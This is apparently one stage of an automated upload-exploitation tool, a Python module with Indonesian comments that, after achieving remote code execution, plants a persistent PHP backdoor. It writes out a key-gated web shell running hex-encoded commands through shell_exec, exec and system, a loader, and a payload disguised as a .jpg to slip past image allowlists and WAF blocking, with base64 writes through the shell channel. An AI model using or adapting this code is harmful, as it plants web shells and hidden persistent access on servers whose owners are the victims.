# stages/s10_persist.py
"""Tahap 10 - Persist: loader bersih di docroot + engine sebagai teks hex.

P8-1: engine diambil dari PAYLOAD USER (ctx.local_file_path) kalau ada, bukan
      lagi konstanta satu baris. Tanpa ini "file manager permanen" tidak mungkin.
P8-3: kalau ctx.via_shell aktif dan channel perintah sudah RCE, loader + engine
      ditulis LEWAT CHANNEL itu (base64 -> decode di target), bukan lewat form.
      Ini yang membuat implant bisa diletakkan walau form memblokir body/WAF.
"""
import base64
import hashlib
import random
import re
import string

from core.stage import BaseStage
from core.context import ScanContext
from core.http import record_status, polite_delay
from stages.s6_control import locate_stored_file, snapshot_files, listing_pages

LOADER_TEMPLATE = (
    "<?php $k=$_GET['k']??''; if(!hash_equals('{key}',$k)) exit;\n"
    "$e=__DIR__.'/{engine_file}';\n"
    "if(!is_readable($e)) exit;\n"
    "$t=sys_get_temp_dir().'/'.md5_file($e).'.inc';\n"
    "if(!is_file($t)) file_put_contents($t, hex2bin(preg_replace('/\\s+/','',file_get_contents($e))));\n"
    "include $t;\n"
)

ENGINE_BODY = b'<?php echo "PERSIST-" . php_uname("s") . "-" . get_current_user(); ?>'

# Channel perintah kecil: tanpa superglobal, perintah dikirim sebagai hex.
# ?k=<key>&w=1 -> cetak __DIR__ (dipakai untuk path tulis lewat shell)
# ?k=<key>&h=<hex(cmd)> -> jalankan cmd
CHANNEL_TEMPLATE = (
    "<?php\n"
    "$k=filter_input(INPUT_GET,'k');\n"
    "if(!is_string($k)||!hash_equals('@@KEY@@',$k)){exit;}\n"
    "if(filter_input(INPUT_GET,'w')){echo __DIR__;exit;}\n"
    "$h=filter_input(INPUT_GET,'h');\n"
    "if(!is_string($h)||$h===''){exit;}\n"
    "$c=hex2bin($h);\n"
    "if($c===false){exit;}\n"
    "$o='';\n"
    "if(function_exists('shell_exec')){$o=(string)shell_exec($c);}\n"
    "if($o===''&&function_exists('exec')){$l=[];exec($c,$l);$o=implode(\"\\n\",$l);}\n"
    "if($o===''&&function_exists('system')){ob_start();system($c);$o=(string)ob_get_clean();}\n"
    "echo $o;\n"
)


class S10Persist(BaseStage):
    @property
    def name(self) -> str:
        return "Tahap 10 - Persist (loader + engine)"

    def can_run(self, ctx: ScanContext) -> bool:
        if not getattr(ctx, "persist_mode", False):
            return False
        if ctx.verdict not in ("RCE", "RCE_THEN_DELETED"):
            return False
        if not ctx.active_form and not getattr(ctx, "via_shell", False):
            return False
        return not ctx.aborted

    # ── sumber engine (P8-1) ───────────────────────────────────────────────
    def _engine_bytes(self, ctx) -> tuple:
        path = getattr(ctx, "local_file_path", None)
        if path:
            try:
                with open(path, "rb") as f:
                    data = f.read()
                if data:
                    print(f"      -> Engine dari payload user: {path} ({len(data)} B)")
                    return data, "user"
            except OSError as e:
                print(f"      [!] Payload user tidak terbaca ({e}); pakai engine bawaan")
        return ENGINE_BODY, "default"

    def run(self, ctx: ScanContext) -> None:
        print(f"  [{self.name}] Mode --persist aktif.")

        engine_bytes, engine_source = self._engine_bytes(ctx)
        engine_hex = engine_bytes.hex().encode("ascii")

        token = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
        engine_name = f"eng_{token}.jpg"          # P6-4: lolos allowlist gambar
        loader_name = f"ldr_{token}.php"
        key = "".join(random.choices(string.ascii_letters + string.digits, k=24))

        loader_body = LOADER_TEMPLATE.format(key=key, engine_file=engine_name).encode("utf-8")

        if getattr(ctx, "via_shell", False) and self._via_shell(
                ctx, token, key, engine_name, loader_name, engine_hex, loader_body,
                engine_bytes):
            return

        form = ctx.active_form
        if not form:
            print("      [!] Tidak ada form aktif dan jalur shell gagal -> persist berhenti")
            return

        self._via_form(ctx, form, token, key, engine_name, loader_name,
                       engine_hex, loader_body, engine_source, engine_bytes)

    # ══════════════════════ jalur 1: lewat form upload ══════════════════════
    def _via_form(self, ctx, form, token, key, engine_name, loader_name,
                  engine_hex, loader_body, engine_source, engine_bytes):
        action_url = form["action_url"]
        field_name = form["file_fields"][0]
        data_fields = form.get("data_fields", {})
        ajax_headers = {"X-Requested-With": "XMLHttpRequest"}
        engine_mime = "image/jpeg" if ctx.gates.get("G-MIME") else "application/octet-stream"

        pages = listing_pages(ctx, form)
        before = snapshot_files(ctx, pages)
        try:
            polite_delay(0.3, 0.8)
            res_e = ctx.client.post(action_url, files={field_name: (engine_name, engine_hex, engine_mime)},
                                    data=data_fields, headers=ajax_headers)
            record_status(ctx, res_e.status_code)
            print(f"      -> Engine {engine_name} dikirim (status {res_e.status_code}, mime {engine_mime})")
        except Exception as e:
            print(f"      [!] Error upload engine: {e}")
            return

        engine_url, engine_stored = locate_stored_file(
            ctx, res_e, engine_name, engine_hex,
            action_url=action_url, strict=False,
            before_snapshot=before, pages=pages,
        )
        if engine_url:
            engine_name = engine_stored or engine_name
            try:
                chk = ctx.client.get(engine_url)
                if chk.content != engine_hex:
                    print(f"      [!] Engine tidak tersimpan apa adanya "
                          f"(md5 {hashlib.md5(chk.content).hexdigest()} != "
                          f"{hashlib.md5(engine_hex).hexdigest()}) -> batalkan persist")
                    ctx.evidence.append(f"Persist dibatalkan: engine re-encode {engine_url}")
                    return
            except Exception as e:
                print(f"      [!] Gagal verifikasi isi engine: {e}")
                return
        if not engine_url:
            print("      [!] Engine tidak tertulis -> batalkan persist")
            ctx.evidence.append("Persist dibatalkan: engine tidak tersimpan")
            return

        before_ldr = snapshot_files(ctx, pages)
        try:
            polite_delay(0.3, 0.8)
            res_l = ctx.client.post(action_url, files={field_name: (loader_name, loader_body, "image/jpeg")},
                                    data=data_fields, headers=ajax_headers)
            record_status(ctx, res_l.status_code)
            print(f"      -> Loader {loader_name} dikirim (status {res_l.status_code})")
        except Exception as e:
            print(f"      [!] Error upload loader: {e}")
            return

        loader_url, loader_stored = locate_stored_file(
            ctx, res_l, loader_name, loader_body,
            action_url=action_url, strict=False,
            before_snapshot=before_ldr, pages=pages,
        )
        if loader_url:
            loader_name = loader_stored or loader_name
        if not loader_url:
            print("      [!] Gagal menemukan URL loader")
            return

        self._verify(ctx, loader_url, key, engine_url, loader_body, engine_hex,
                     engine_source, engine_bytes, via="form")

    # ══════════════════════ jalur 2: lewat channel shell (P8-3) ═════════════
    def _via_shell(self, ctx, token, key, engine_name, loader_name,
                   engine_hex, loader_body, engine_bytes) -> bool:
        print("      [~] Jalur shell: menyiapkan channel perintah dulu...")
        form = ctx.active_form
        if not form:
            print("      [!] Tidak ada form untuk menaruh channel -> jalur shell dilewati")
            return False

        chan_key = "".join(random.choices(string.ascii_letters + string.digits, k=20))
        chan_body = CHANNEL_TEMPLATE.replace("@@KEY@@", chan_key).encode("utf-8")
        chan_name = f"ch_{token}.php"
        chan_url = self._put(ctx, form, chan_name, chan_body)

        if not chan_url:
            return False

        def cmd(c: str):
            h = c.encode("utf-8").hex()
            try:
                r = ctx.client.get(chan_url + f"?k={chan_key}&h={h}")
                record_status(ctx, r.status_code)
                return r.text
            except Exception as e:
                print(f"      [!] channel error: {e}")
                return ""

        probe_out = cmd("id")
        if "uid=" not in probe_out:
            print(f"      [!] Channel tidak mengeksekusi perintah (output: {probe_out[:60]!r})")
            return False
        print(f"      [v] Channel RCE aktif: {probe_out.strip()[:80]}")

        try:
            remote_dir = ctx.client.get(chan_url + f"?k={chan_key}&w=1").text.strip()
        except Exception:
            remote_dir = ""
        if not remote_dir:
            remote_dir = chan_url.rsplit("/", 1)[0]
        print(f"      -> Direktori target (dari channel): {remote_dir}")

        engine_path = f"{remote_dir}/{engine_name}"
        loader_path = f"{remote_dir}/{loader_name}"

        if not self._write_remote(cmd, engine_path, engine_hex, "engine"):
            return False
        if not self._write_remote(cmd, loader_path, loader_body, "loader"):
            return False

        loader_url = chan_url.rsplit("/", 1)[0] + "/" + loader_name
        try:
            v = ctx.client.get(loader_url)
            record_status(ctx, v.status_code)
        except Exception as e:
            print(f"      [!] Loader hasil tulis-shell tidak bisa diakses: {e}")
            return False
        if v.status_code != 200:
            print(f"      [!] Loader hasil tulis-shell status {v.status_code}")
            return False

        return self._verify(ctx, loader_url, key,
                            chan_url.rsplit("/", 1)[0] + "/" + engine_name,
                            loader_body, engine_hex, "user", engine_bytes, via="shell")

    def _put(self, ctx, form, filename, content):
        field = form["file_fields"][0]
        pages = listing_pages(ctx, form)
        before = snapshot_files(ctx, pages)
        mime = "image/jpeg" if ctx.gates.get("G-MIME") else "application/octet-stream"
        try:
            polite_delay(0.3, 0.8)
            res = ctx.client.post(form["action_url"], files={field: (filename, content, mime)},
                                  data=form.get("data_fields", {}),
                                  headers={"X-Requested-With": "XMLHttpRequest"})
            record_status(ctx, res.status_code)
        except Exception as e:
            print(f"      [!] Upload {filename} gagal: {e}")
            return None
        url, _n = locate_stored_file(ctx, res, filename, content,
                                     action_url=form["action_url"], strict=False,
                                     before_snapshot=before, pages=pages)
        if not url:
            print(f"      [!] {filename} tidak ditemukan setelah upload")
        return url

    def _write_remote(self, cmd, path, data: bytes, label) -> bool:
        b64 = base64.b64encode(data).decode("ascii")
        chunks = [b64[i:i + 3000] for i in range(0, len(b64), 3000)]
        for i, chunk in enumerate(chunks):
            op = ">" if i == 0 else ">>"
            out = cmd(f"printf '%s' '{chunk}' | base64 -d {op} '{path}'")
            if "not found" in out.lower() or "denied" in out.lower():
                print(f"      [!] Tulis {label} gagal: {out.strip()[:80]}")
                return False
        got = cmd(f"md5sum '{path}' | cut -d' ' -f1").strip().splitlines()
        remote_md5 = got[0].strip() if got else ""
        local_md5 = hashlib.md5(data).hexdigest()
        if remote_md5 and remote_md5 != local_md5:
            print(f"      [!] {label} md5 beda (remote {remote_md5} != {local_md5})")
            return False
        print(f"      [v] {label} ditulis lewat shell: {path} "
              f"({len(data)} B, md5 {local_md5[:12]}…{'' if remote_md5 else ' [md5 tak terbaca]'})")
        return True

    # ══════════════════════ verifikasi bersama ══════════════════════════════
    def _verify(self, ctx, loader_url, key, engine_url, loader_body, engine_hex,
                engine_source, engine_bytes, via) -> bool:
        try:
            v_no = ctx.client.get(loader_url)
            if v_no.status_code == 200 and len(v_no.content) == 0:
                print("      [v] Loader tanpa key -> 0 byte (OK)")
            else:
                print(f"      [!] Loader tanpa key balas {len(v_no.content)} byte")

            v_ok = ctx.client.get(loader_url + "?k=" + key)
            ok = v_ok.status_code == 200 and len(v_ok.content) > 0
            if ok and engine_source == "default":
                ok = "PERSIST-" in v_ok.text
            if not ok:
                print(f"      [!] Loader tidak mengeksekusi engine (status {v_ok.status_code})")
                print(f"         Body: {v_ok.text[:200]!r}")
                return False

            print(f"      [v] LOADER AKTIF (via {via})! Output: {v_ok.text.strip()[:160]!r}")
            ctx.evidence.append(f"PERSIST loader ({via}): {loader_url}?k={key}")
            ctx.evidence.append(f"ENGINE (hex-as-text): {engine_url} "
                                f"[{engine_source}, {len(engine_bytes)} B asli]")
            ctx.phpinfo["persist"] = {
                "via": via,
                "loader_url": loader_url,
                "loader_key": key,
                "engine_url": engine_url,
                "engine_source": engine_source,
                "engine_size": len(engine_bytes),
                "engine_md5": hashlib.md5(engine_hex).hexdigest(),
                "loader_md5": hashlib.md5(loader_body).hexdigest(),
                "cleanup": (f"rm -f {loader_url.rsplit('/', 1)[-1]} "
                            f"{engine_url.rsplit('/', 1)[-1]}"),
            }
            ctx.attempts.append({"kind": "persist", "filename": loader_url.rsplit("/", 1)[-1],
                                 "url": loader_url, "marker": "loader", "status": 200})
            ctx.attempts.append({"kind": "persist", "filename": engine_url.rsplit("/", 1)[-1],
                                 "url": engine_url, "marker": "engine", "status": 200})
            return True
        except Exception as e:
            print(f"      [!] Error verifikasi loader: {e}")
            return False
